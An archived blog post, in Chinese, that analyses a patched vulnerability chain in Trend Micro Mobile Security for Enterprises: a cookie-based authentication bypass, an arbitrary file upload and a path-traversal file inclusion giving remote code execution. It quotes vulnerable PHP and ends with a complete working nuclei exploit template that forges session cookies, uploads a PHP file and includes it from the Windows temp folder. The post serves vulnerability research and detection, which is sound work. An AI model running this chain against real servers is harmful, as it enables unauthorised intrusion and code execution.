---
title: Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/trend-micro-mobile-security-rce
published_at: '2023-05-16'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- CVE
- PHP
- getshell
- bypass
- upload
summary: WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。
license: 版权归原作者所有
content_hash: sha256:db2d6c9650910aecc1fd5831ad81c0c77ad3871832be2a7aa4b848814e667876
---

> **原文标题**：Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/trend-micro-mobile-security-rce>
> **发布日期**：2023-05-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

Y4er2023年5月16日更新于 2023年12月8日6 分钟阅读

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

文章目录

[漏洞通告](#漏洞通告)[安装](#安装)[漏洞分析](#漏洞分析)[权限绕过](#权限绕过)[文件上传](#文件上传)[文件包含](#文件包含)[串起来](#串起来)[exp](#exp)[总结](#总结)

组合拳

## 漏洞通告

![image.png](./images/01.webp)

<https://success.trendmicro.com/dcx/s/solution/000293106?language=en_US>

WFUser权限绕过+set_certificates_config文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

## 安装

<https://downloadcenter.trendmicro.com/index.php?regs=nabu&prodid=83>

3278版本的[readme中](https://files.trendmicro.com/documentation/tmms_98_sp5_cp4/tmms-ee_9.8_sp5_patch4_readme_server.txt)写了修复了权限绕过，所以下载3223版本

![image.png](./images/02.webp)

安装用server 2008或者2012，不然有的vc库不兼容，还要先装iis并且启用cgi、http redirect、iis6兼容等，具体看安装手册

<https://docs.trendmicro.com/all/ent/tmms-ee/v9.5/en-us/tmms-ee_9.5_idg.pdf>

Chapter 2中讲了具体的安装步骤，不再赘述。

![image.png](./images/03.webp)

## 漏洞分析

diff3223和3278版本的代码

### 权限绕过

对应的CVE是CVE-2023-32523 CVE-2023-32524，一个是widget，一个是widgetforsecurity，代码是一样的。对比补丁

![image.png](./images/04.webp)

漏洞点在于左侧代码`product_auth.php`从cookie中取值并以逗号分割将下标为1的索引值赋值给`$_SESSION['UserName']`，导致可以伪造用户。

![image.png](./images/05.webp)

product_auth.php被包含在`widget/inc/session_auth.php`中用来做权限校验和csrf校验

```php
<?php
	require_once(dirname(__FILE__)."/config.php");
    session_set_cookie_params(0, WF_COOKIE_PATH);
	// include product's authentication
	$product_auth_file = WP_HOME."/inc/product_auth.php";
	if( file_exists($product_auth_file) ) {
		require_once($product_auth_file);
	}

	// WidgetFramework session control
	if( !isset($_SESSION) ) {
		session_start();
	}

	// create CSRF token in advance
	WF::getSecurityFactory()->getHttpToken()->getGuardToken();

	if( $GLOBALS['wfconf_prevent_csrf'] == true ){	// To prevent proxy from being attacked by CSRF
		require_once (dirname(__FILE__) . "/class/proxy/ProxyCSRFTokenFilter.php");
	    $proxyChecker = WF::getProxyFactory()->getProxyRequestChecker();
	    $proxyChecker->add( new WFProxyCSRFTokenFilter() );
	}
```

在用户类WFUser的构造函数中`__construct`

```php
public function __construct(){
    mydebug_log("[WFUSER] __construct()");

    // check $_SESSION
    if(! isset($_SESSION)){
        mydebug_log("[WFUSER] __construct() Invalid session");
        $this->errMessage = "Invalid session. (probably need session_start())";
        return;
    }
    // create database
    $this->createUserDB();
    if($this->userdb->isFailed()){
        return false;
    }
}
```

只是简单判断了session，所以这里可以伪造用户。

### 文件上传

`\WFProxy::RetriveData`中增加了后缀校验

![image.png](./images/06.webp)

这两个case分支都可以任意文件上传，但是第一个add_app_file会将文件传到`uploads/`目录下，而这个产品的目录下默认是没有可写权限，并且没有uploads这个目录的，所以会失败。

![image.png](./images/07.webp)

利用点在set_certificates_config分支，他会将文件写入temp目录，默认window是`C:\windows\temp\`下。

查找调用关系之后构造请求包如图

![image.png](./images/08.webp)

文件路径的输出是我debug加的，请自行忽略。

### 文件包含

getWidgetPoolManager中加了包含白名单

![image.png](./images/09.webp)

他会包含一个文件名为PoolManager.php的php文件，可以跨目录，所以配合上文的set_certificates_config包含temp下的php文件即可

查找函数调用关系后在widget/inc/widget_package_manager.php中进行文件包含

请求包如下

![image.png](./images/10.webp)

### 串起来

上文说到权限校验交由`widget/inc/session_auth.php`来校验，在`widget/proxy_controller.php`中包含了该文件

```php
<?php
////require(dirname(__FILE__).'/proxy_controller_mock.php');
if(!defined("IS_LOAD_TASK_CONTROLLER")){
    require_once (dirname(__FILE__) . "/inc/session_auth.php");         [1]
    // we don't have to update $_SESSION
    ob_start(); // we buffer everything, because we need to update $_SESSION anytime
    session_write_close();
}else{
...
}
...
/* check module */
$server_module = $g_GetPost['module'];
mydebug_log("[PROXY-REQUEST] module: " . $server_module);
$isDirectoryTraversal = WF::getSecurityFactory()->getSanitize()->isDirectoryTraversal($server_module);
if(true === $isDirectoryTraversal){
    mydebug_log("Bad guy come in!!");
    proxy_error(WF_PROXY_ERR_INIT_INVALID_MODULE, WF_PROXY_ERR_INIT_INVALID_MODULE_MSG);
}
$intUserGeneratedInfoOfWidget = (array_key_exists('userGenerated', $g_GetPost)) ? $g_GetPost['userGenerated'] : 0;
if($intUserGeneratedInfoOfWidget == 1){
    $strProxyDir = USER_GENERATED_PROXY_DIR;
}else{
    $strProxyDir = PROXY_DIR;
}
$myproxy_file = $strProxyDir . "/" . $server_module . "/Proxy.php";
// does file exist?
if(file_exists($myproxy_file)){
    include ($myproxy_file);            [2]
}else{
    proxy_error(WF_PROXY_ERR_INIT_INVALID_MODULE, WF_PROXY_ERR_INIT_INVALID_MODULE_MSG);
}

// does class exist?
if(! class_exists("WFProxy")){
    proxy_error(WF_PROXY_ERR_INIT_MODULE_ERROR, WF_PROXY_ERR_INIT_MODULE_ERROR_MSG);
}
$request = new WFProxy($g_GetPost, $wfconf_dbconfig);       [3]
...
// proxy excutes tasks
mydebug_log("[PROXY-REQUEST] proxy exec.");
$request->proxy_exec();     [4]
...
?>
```

2标根据module参数包含不同的模块，然后通过创建模块中的WFProxy类对象来执行`proxy_exec()`

其中WFProxy类继承了ABaseProxy抽象类，在ABaseProxy的构造函数中判断了session中是否有uid

```php
public function __construct($args, $dbconfig){
    $this->cgiArgs = $args;
    $this->errCode = WF_PROXY_ERR_NONE;
    $this->errMessage = "";
    $this->httpObj = new WFHttpTalk();
    // http default settings
    $this->httpObj->setTimeout_connect(WFPROXY_TIMEOUT_CONNECT);
    $this->httpObj->setTimeout(WFPROXY_TIMEOUT);
    // check userid (for permission checking)
    if(isset($_SESSION['uid'])){
        $this->userid = $_SESSION['uid'];
    }else{
        $this->errCode = WF_PROXY_ERR_INIT_INVALID_USERID;
        $this->errMessage = WF_PROXY_ERR_INIT_INVALID_USERID_MSG;
        return;
    }
    ...
}
```

所以除了伪造UserName以外，还需要伪造session[‘uid’]

在`WFUser::loaduser_byuid`函数中

```php
public function loaduser_byuid($uid){
    mydebug_log("[WFUSER] loaduser_byuid() " . $uid);
    // load user
    $uinfolist = $this->userdb->get_users($uid);
    if($this->userdb->isFailed()){
        mydebug_log("[WFUSER] loaduser_byuid() : get_users failed");
        return false;
    }
    // no exists
    if(! isset($uinfolist[0])){
        mydebug_log("[WFUSER] loaduser_byuid() : get_users - no user");
        return false;
    }
    // get userinfo
    $this->userinfo = $uinfolist[0];
    mydebug_log("[WFUSER] loaduser_byuid() : ok mail = " . $this->userinfo['email']);
    return true;
}
```

可以通过uid参数查询数据库将userinfo赋值给WFUser的userinfo字段，然后在binduser函数中

```php
public function binduser(){
    mydebug_log("[WFUSER] binduser()");
    $_SESSION['uniqueid'] = $this->gencode();
    $_SESSION['uid'] = $this->userinfo['id'];
    mydebug_log("[WFUSER] binduser() uniqueid: " . $_SESSION['uniqueid']);
    mydebug_log("[WFUSER] binduser() uid: " . $_SESSION['uid']);
    setcookie("un", $_SESSION['uniqueid'], 0, WF_COOKIE_PATH);
    setcookie("userID", $this->userinfo['id'], 0, WF_COOKIE_PATH);
    $lang = isset($_COOKIE['CONSOLE_LANG']) ? $_COOKIE['CONSOLE_LANG'] : $this->userinfo['lang'];
    $_SESSION['WGF_LANG'] = $lang;
    setcookie("LANG", $lang, 0, WF_COOKIE_PATH);
    mydebug_log("[WFUSER] binduser() cookie un: " . $_SESSION['uniqueid']);
    mydebug_log("[WFUSER] binduser() cookie userID: " . $this->userinfo['id']);
    mydebug_log("[WFUSER] binduser() cookie LANG: " . $this->userinfo['lang']);
    // the final step of binding
    $this->auth = true;
}
```

将uid写入session，所以我们可以找loaduser_byuid的函数调用，即recover_session_byuid<-standalone_user_init

```php
public function recover_session_byuid($uid){
    mydebug_log("[WFUSER] recover_session_byuid() " . $uid);
    if(false == $this->loaduser_byuid($uid)){           [1]
        mydebug_log("[WFUSER] recover_session_byuid() failed");
        return false;
    }
    return $this->recover_session();   [3]
}
public function standalone_user_init(){
    mydebug_log("[WFUSER] standalone_user_init()");
    if(isset($_COOKIE['userID'])){
        return $this->recover_session_byuid($_COOKIE['userID']);    [2]
    }
    mydebug_log("[WFUSER] standalone_user_init(): cookie userID isn't set");
    return false;
}
private function recover_session(){
    mydebug_log("[WFUSER] recover_session()");
    // check is the user session exist?
    if(! isset($_SESSION['uniqueid'])){
        mydebug_log("[WFUSER] recover_session(): session uniqueid isn't set");
        return false;
    }
    // yes, try to compare
    if($_SESSION['uniqueid'] != $this->gencode()){
        // session invalid
        mydebug_log("[WFUSER] recover_session(): code mismatch");
        return false;
    }
    $this->binduser();    [4]
    return true;
}
```

2标刚好从COOKIE中取userid，standalone_user_init在widget/index.php被调用，然后在4标将cookie中的userid赋值给session[‘uid’]，到此即可完整实现权限绕过。

## exp

给出nuclei的模板

```yaml
id: CVE-2023-32523
info:
  name: Trend Micro Mobile Security for Enterprises widget WFUser Authentication Bypass Vulnerability
  author: Y4er
  severity: critical
  description: 由于WFUser设计不合理导致可以权限绕过并且通过CVE-2023-32525任意文件上传配合CVE-2023-32527文件包含RCE
  reference:
    - https://www.zerodayinitiative.com/advisories/ZDI-23-587/
    - https://success.trendmicro.com/dcx/s/solution/000293106?language=en_US
  tags: cve,cve2023,Trend Micro,rce,http,bypass,mdm,Mobile Security,CVE-2023-32527,CVE-2023-32523,CVE-2023-32525

variables:
  ra: "{{to_lower(rand_base(6))}}"

requests:
  - raw:
      - |+
        GET /mdm/web/widget/inc/session_auth.php HTTP/1.1
        Host: {{Hostname}}
        Cookie: session_info={{ra}},root,1,1,1;

      - |+
        GET /mdm/web/widget/index.php HTTP/1.1
        Host: {{Hostname}}
        Cookie: session_info={{ra}},root,1,1,1;userID=1;

      - |+
        POST /mdm/web/widget/proxy_controller.php HTTP/1.1
        Host: {{Hostname}}
        Cookie: session_info={{ra}},root,1,1,1;userID=1;
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryUJ9sOi87CDClUSFu
        Accept: application/json
        X-Requested-With: XMLHttpRequest
        X-Csrftoken: {{csrf}}

        ------WebKitFormBoundaryUJ9sOi87CDClUSFu
        Content-Disposition: form-data; name="module"

        modTMMSPM
        ------WebKitFormBoundaryUJ9sOi87CDClUSFu
        Content-Disposition: form-data; name="tmms_action"

        set_certificates_config
        ------WebKitFormBoundaryUJ9sOi87CDClUSFu
        Content-Disposition: form-data; name="cert_file_name";filename="PoolManager.php"
        Content-type:text/plain

        <?php echo md5('12345678');?>
        ------WebKitFormBoundaryUJ9sOi87CDClUSFu--

      - |+
        POST /mdm/web/widget/inc/widget_package_manager.php HTTP/1.1
        Host: {{Hostname}}
        Cookie: session_info={{ra}},root,1,1,1;userID=1;
        Content-Type: application/x-www-form-urlencoded
        Accept: application/json
        X-Requested-With: XMLHttpRequest
        X-Csrftoken: {{csrf}}

        {"act":"check","update_type":"..\\..\\..\\..\\..\\..\\..\\..\\..\\Windows\\Temp\\"}

    req-condition: true
    cookie-reuse: true
    matchers:
      - type: word
        part: body
        condition: and
        words:
          - "{{md5('12345678')}}"

    extractors:
      - type: kval
        name: sessionid
        internal: true
        part: body_1
        kval:
          - PHPSESSID
      - type: kval
        name: csrf
        internal: true
        part: body_2
        kval:
          - wf_CSRF_token
```

启用了`cookie-reuse`，所以请求的cookie是会自动合并的。

## 总结

一个很漂亮的fullchain。

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**Moxa MXsecurity 硬编码认证绕过/SSH伪shell命令注入**](/posts/mxsecurity-command-injection-and-hardcoded-credential/)

[下一篇 →**Harmony dotnet中的动态patch**](/posts/harmony-dotnet-patch/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年2月22日2 分钟阅读

## [CVE-2022-23131 Zabbix Web Frontend Bypassing the SAML SSO Authentication](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)

zabbix5.4的虚拟机 配置saml sso登录。文章进一步梳理环境搭建、漏洞分析、后利用等内容。

[#CVE](/tags/CVE/)[#zabbix](/tags/zabbix/)[#bypass](/tags/bypass/)[#PHP](/tags/PHP/)

[→](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年8月14日1 分钟阅读

## [CVE-2022-22955 VMware Workspace ONE Access OAuth2TokenResourceController Auth Bypass](/posts/cve-2022-22955-vmware-workspace-one-access-oauth2tokenresourcecontroller-auth-bypass/)

generateActivationToken为oauth2客户端生成激活码。

[#Java](/tags/Java/)[#bypass](/tags/bypass/)[#CVE](/tags/CVE/)

[→](/posts/cve-2022-22955-vmware-workspace-one-access-oauth2tokenresourcecontroller-auth-bypass/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年8月14日3 分钟阅读

## [CVE-2022-31656 VMware Workspace ONE Access UrlRewriteFilter 权限绕过](/posts/cve-2022-31656-vmware-workspace-one-access-urlrewritefilter-auth-bypass/)

Petrus Viet在UrlRewriteFilter过滤器中找到了用RequestDispatcher绕过权限校验的点。

[#Java](/tags/Java/)[#bypass](/tags/bypass/)[#CVE](/tags/CVE/)

[→](/posts/cve-2022-31656-vmware-workspace-one-access-urlrewritefilter-auth-bypass/)
